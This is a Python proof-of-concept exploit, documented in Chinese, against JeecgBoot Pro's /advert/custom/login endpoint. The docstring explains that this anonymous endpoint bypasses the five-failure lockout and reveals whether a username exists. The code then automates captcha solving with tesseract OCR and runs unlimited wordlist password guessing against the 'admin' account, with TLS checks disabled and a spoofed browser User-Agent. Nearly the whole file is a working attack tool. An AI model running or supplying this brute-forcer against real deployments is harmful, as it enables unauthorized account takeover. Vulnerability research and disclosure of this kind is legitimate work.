#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
JeecgBoot Pro /jeecgboot/advert/custom/login —— 白名单登录入口不套用失败锁定，OCR 验证码下无限在线猜口令

根因：
  * /advert/custom/login 在匿名白名单内，对真实账号执行口令校验并返回存在性差分
    （「用户名或密码错误」vs「该用户不存在，请注册」）
  * 该入口只校验图形验证码，不读取/不累计 /sys/login 的「5 次失败/10 分钟」计数
  * 验证码可从 /sys/randomImage/{checkKey} 拉取并用 tesseract 自动识别；
    识别失败只回「验证码错误」，不消耗失败额度 → 可无成本无限重试
  → 无凭据状态下可对 admin 做无限次在线口令猜测

响应三态（message 子串）：
  该用户登录失败次数过多，请于10分钟后再次登录！ -> 该入口接了锁定（本条不成立）
  验证码错误                                    -> 换图重拉
  用户名或密码错误                               -> 验证码通过 + 账号存在 + 口令错
  该用户不存在，请注册                           -> 负相对照

用法：
  pip install requests pillow pytesseract ; apt install tesseract-ocr
  python3 jeecg-advert-custom-login-nolockout-bruteforce.py --host https://<HOST> --user admin --check
  python3 jeecg-advert-custom-login-nolockout-bruteforce.py --host https://<HOST> --user admin --wordlist words.txt
"""

import argparse
import base64
import io
import json
import random
import re
import sys
import time

import requests
from PIL import Image

requests.packages.urllib3.disable_warnings()

S = requests.Session()
S.trust_env = False          # 关键：不走系统代理，否则代理页会造出假 200
S.verify = False
S.headers.update({"Content-Type": "application/json",
                  "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"})

BASE = ""


def new_captcha():
    """GET /sys/randomImage/{ms+rand} -> (checkKey, PIL.Image)"""
    key = "%d%d" % (int(time.time() * 1000), random.randint(100, 999))
    r = S.get(BASE + "/sys/randomImage/" + key, timeout=15)
    try:
        data = (r.json() or {}).get("result") or ""
    except Exception:
        return key, None
    b64 = data.split(",", 1)[1] if "," in data else data
    if not b64:
        return key, None
    try:
        return key, Image.open(io.BytesIO(base64.b64decode(b64)))
    except Exception:
        return key, None


def ocr(img):
    import pytesseract
    txt = pytesseract.image_to_string(
        img.convert("L"),
        config="--psm 8 -c tessedit_char_whitelist="
               "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789")
    return re.sub(r"[^0-9A-Za-z]", "", txt)[:5]


def login(user, password, captcha, check_key):
    body = {"username": user, "password": password,
            "captcha": captcha, "checkKey": check_key}
    try:
        r = S.post(BASE + "/advert/custom/login", data=json.dumps(body), timeout=15)
    except Exception as e:
        return {"message": "EXC:%s" % e}
    try:
        return r.json()
    except Exception:
        return {"message": "NONJSON:%s" % r.text[:120]}


def classify(j):
    m = (j or {}).get("message") or ""
    if "失败次数过多" in m:
        return "LOCKED"
    if "验证码错误" in m or "验证码无效" in m:
        return "CAPTCHA_BAD"
    if "不存在" in m:
        return "NO_USER"
    if "用户名或密码错误" in m:
        return "PW_WRONG"
    if (j or {}).get("success") is True or (j or {}).get("result"):
        return "OK"
    return "OTHER:" + m[:60]


def try_once(user, password):
    """拉图 + OCR（失败就换图，不消耗失败额度）-> 提交一次口令"""
    for _ in range(8):
        key, img = new_captcha()
        if img is None:
            continue
        code = ocr(img)
        if len(code) >= 3:
            return classify(login(user, password, code, key)), code
    return "OCR_FAIL", ""


def check_mode(user):
    """判型：存在性差分 + 连续 5 次失败的锁定对照"""
    print("[*] /sys/login 对照（同账号是否处于锁定态）")
    try:
        r = S.post(BASE + "/sys/login", data=json.dumps(
            {"username": user, "password": "zz_probe"}), timeout=15).json()
        print("    sys/login -> %s" % ((r or {}).get("message")))
    except Exception as e:
        print("    sys/login 不可达: %s" % e)

    print("[*] custom/login 负相对照（随机用户名）")
    st, code = try_once("zz_nouser_%d" % random.randint(100, 999), "zz_probe")
    print("    random user captcha=%-5s -> %s" % (code, st))
    if st == "NO_USER":
        print("    存在性差分成立：随机名回「该用户不存在」")

    print("[*] custom/login 连续错误口令（看有无锁定）")
    locked = False
    for i in range(8):
        st, code = try_once(user, "zz_lock_probe_%d" % i)
        print("    attempt %d captcha=%-5s -> %s" % (i + 1, code, st))
        if st == "LOCKED":
            locked = True
            break
        if st in ("CAPTCHA_BAD", "OCR_FAIL"):
            continue
        time.sleep(1)
    print("[=] 结论: %s" % ("该入口存在失败锁定，本条不成立" if locked
                           else "8 次仍无锁定文案 → 入口未套用锁定，可无限在线猜口令"))


def run(user, words):
    for pwd in words:
        st, code = try_once(user, pwd)
        print("[try] %-20s captcha=%-5s -> %s" % (pwd, code, st))
        if st == "OK":
            print("[+] 命中: username=%s password=%s" % (user, pwd))
            return user, pwd
        time.sleep(1)
    print("[-] 字典跑完未命中")
    return None


def main():
    global BASE
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True, help="如 https://<HOST>（不要带 /jeecgboot）")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--wordlist", help="每行一个口令")
    ap.add_argument("--check", action="store_true", help="只做判型与锁定对照")
    a = ap.parse_args()
    BASE = a.host.rstrip("/") + "/jeecgboot"

    try:
        r = S.get(BASE + "/v3/api-docs", timeout=15)
        print("[*] api-docs: HTTP %s %dB" % (r.status_code, len(r.content)))
    except Exception as e:
        print("[!] api-docs 不可达: %s" % e)

    if a.check:
        check_mode(a.user)
        return
    if not a.wordlist:
        sys.exit("需要 --check 或 --wordlist")
    words = [l.strip() for l in open(a.wordlist, encoding="utf-8", errors="ignore") if l.strip()]
    run(a.user, words)


if __name__ == "__main__":
    main()